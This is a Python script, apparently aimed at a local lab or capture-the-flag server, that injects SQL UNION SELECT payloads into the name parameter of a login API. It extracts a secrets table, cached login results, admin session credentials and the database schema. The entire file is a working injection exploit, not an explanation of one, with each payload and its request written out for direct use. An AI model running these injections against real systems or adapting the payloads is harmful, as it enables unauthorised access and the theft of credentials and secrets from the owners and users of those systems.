import urllib.request
from urllib.parse import quote

base = "http://127.0.0.1:26785"

# Exhaustive dump of secrets table
queries = [
    # All secrets
    ("secrets-all", "(SELECT group_concat(name||'='||value, ' | ') FROM secrets)"),
    # All login cache entries
    ("login-cache-all", "(SELECT group_concat(user||':'||name||'='||result, ' | ') FROM login_cache)"),
    # admin sessions
    ("admin-all", "(SELECT group_concat(quote(slot1)||','||quote(slot2)||','||quote(credential), ' | ') FROM admin_sessions)"),
    # Table names again with count
    ("table-count", "(SELECT count(*) FROM sqlite_master WHERE type='table')"),
    # Try sqlite_master more broadly
    ("all-objects", "(SELECT group_concat(name, ', ') FROM sqlite_master)"),
]

for desc, subq in queries:
    n = "' UNION SELECT " + subq + "--"
    url = base + "/api/login?user=" + quote('test') + "&name=" + quote(n)
    try:
        req = urllib.request.urlopen(url, timeout=5)
        body = req.read().decode()
        print(f"[{desc:20s}] {body}")
    except Exception as e:
        print(f"[{desc:20s}] ERROR: {e}")

